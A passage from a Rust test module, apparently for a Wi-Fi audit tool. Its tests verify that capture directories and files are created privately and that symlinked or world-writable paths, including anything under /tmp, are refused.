        write_secure(&p, b"secret").unwrap();
        assert_eq!(fs::metadata(&p).unwrap().mode() & 0o777, 0o600);
        // a second create_new on the same path must fail rather than clobber
        assert!(write_secure(&p, b"other").is_err());
        assert_eq!(fs::read_to_string(&p).unwrap(), "secret");
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn it_refuses_to_build_underneath_a_directory_somebody_else_could_write() {
        // The check that canonicalizes alone would pass this: the RESOLVED chain is private, but the
        // LEXICAL path - the string creation actually uses - goes through a directory anyone can
        // write in, and that is where a planted symlink lives.
        let base = test_base().join(format!("wa-lex-{}", std::process::id()));
        let _ = fs::remove_dir_all(&base);
        DirBuilder::new().recursive(true).mode(0o700).create(&base).unwrap();
        let open = base.join("shared");
        DirBuilder::new().mode(0o777).create(&open).unwrap();
        fs::set_permissions(&open, fs::Permissions::from_mode(0o777)).unwrap();
        let target = open.join("Wi-Fi Audit/Captures");
        let e = ensure_out(&target).expect_err("must not create under a world-writable ancestor");
        assert!(e.contains("writable beyond its owner"), "{e}");
        assert!(!target.exists(), "and it must not have been created anyway: {target:?}");
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn a_symlink_inside_the_path_is_refused_rather_than_followed_when_creating() {
        let base = test_base().join(format!("wa-sym-{}", std::process::id()));
        let _ = fs::remove_dir_all(&base);
        DirBuilder::new().recursive(true).mode(0o700).create(&base).unwrap();
        let real = base.join("real");
        DirBuilder::new().mode(0o700).create(&real).unwrap();
        let link = base.join("link");
        std::os::unix::fs::symlink(&real, &link).unwrap();
        // Creating THROUGH a link means the directory that lands is not the one the path names, so
        // the tool refuses instead of resolving it quietly.
        let e = ensure_out(&link.join("Captures")).expect_err("a symlinked component must be refused");
        assert!(e.contains("symlink"), "{e}");
        assert!(!real.join("Captures").exists(), "nothing may be created through the link: {e}");
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn creating_the_capture_dir_never_modifies_a_directory_that_already_existed() {
        // The bug this guards: create_dir_all + set_permissions on an operator-supplied path, run
        // BEFORE check_outdir. That chmods through a symlinked leaf and silently "fixes" an unsafe
        // location instead of refusing it.
        use std::os::unix::fs::PermissionsExt;
        let base = test_base().join(format!("wa-ensure-{}", std::process::id()));
        let _ = fs::remove_dir_all(&base);
        DirBuilder::new().recursive(true).mode(0o700).create(&base).unwrap();

        // 1. A missing nested path is created, and the leaf is 0700 whatever the umask said.
        let fresh = base.join("Application Support/Wi-Fi Audit/Captures");
        ensure_out(&fresh).expect("must create the chain");
        let m = fs::metadata(&fresh).unwrap().permissions().mode() & 0o777;
        assert_eq!(m, 0o700, "a directory we created is ours to make private");
        ensure_out(&fresh).expect("an existing directory is not an error");

        // 2. An existing world-writable directory is LEFT ALONE - and then refused. Silently
        //    repermissioning it would erase the very signal check_outdir exists to report.
        let unsafe_dir = base.join("shared");
        DirBuilder::new().mode(0o777).create(&unsafe_dir).unwrap();
        fs::set_permissions(&unsafe_dir, fs::Permissions::from_mode(0o777)).unwrap();
        ensure_out(&unsafe_dir).expect("it exists and is a directory");
        let after = fs::metadata(&unsafe_dir).unwrap().permissions().mode() & 0o777;
        assert_eq!(after, 0o777, "ensure_out must not repair a location it did not create");
        assert!(check_outdir(&unsafe_dir).is_err(), "and the refusal must still happen");

        // 3. A symlinked leaf is refused, and what it points at keeps its own mode.
        let victim = base.join("victim");
        DirBuilder::new().mode(0o755).create(&victim).unwrap();
        fs::set_permissions(&victim, fs::Permissions::from_mode(0o755)).unwrap();
        let link = base.join("captures-link");
        std::os::unix::fs::symlink(&victim, &link).unwrap();
        assert!(ensure_out(&link).is_err(), "a symlink is not a capture directory");
        let v = fs::metadata(&victim).unwrap().permissions().mode() & 0o777;
        assert_eq!(v, 0o755, "chmod followed the link - the tool reached outside its path");
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn outdir_refuses_writable_or_symlinked_paths() {
        // Deliberately NOT under /tmp: /tmp is 1777, and check_outdir refuses any
        // world-writable ancestor on purpose - a sticky bit stops others renaming
        // your file, but it does not stop them creating the predictable name first.
        let home = test_base();
        let dir = home.join(format!("wifi-audit-test-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        let _ = DirBuilder::new().mode(0o700).create(&dir);
        assert!(check_outdir(&dir).is_ok(), "a private dir in $HOME must be accepted");
        let link = home.join(format!("wifi-audit-link-{}", std::process::id()));
        let _ = fs::remove_file(&link);
        std::os::unix::fs::symlink(&dir, &link).unwrap();
        assert!(check_outdir(&link).is_err(), "a symlinked --out must be refused");
        let world = home.join(format!("wifi-audit-world-{}", std::process::id()));
        let _ = fs::remove_dir_all(&world);
        mkdir_writable_by_all(&world);
        assert!(check_outdir(&world).is_err(), "a 0777 --out must be refused");
        let _ = fs::set_permissions(&world, std::fs::Permissions::from_mode(0o700));
        assert!(check_outdir(&world).is_ok(), "accepted once the write bits are cleared");
        let _ = fs::remove_file(&link);
        let _ = fs::remove_dir_all(&world);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn tmp_is_refused_as_an_ancestor_by_design() {
        // documents the consequence rather than hiding it: --out under /tmp fails
        let probe = Path::new("/tmp");
        if let Ok(m) = fs::metadata(probe) {
            if m.mode() & 0o022 != 0 {
                let d = probe.join(format!("wifi-audit-tmp-{}", std::process::id()));
                let _ = DirBuilder::new().mode(0o700).create(&d);
                assert!(check_outdir(&d).is_err(), "/tmp ancestor must be refused");
                let _ = fs::remove_dir_all(&d);
            }
        }
    }
}
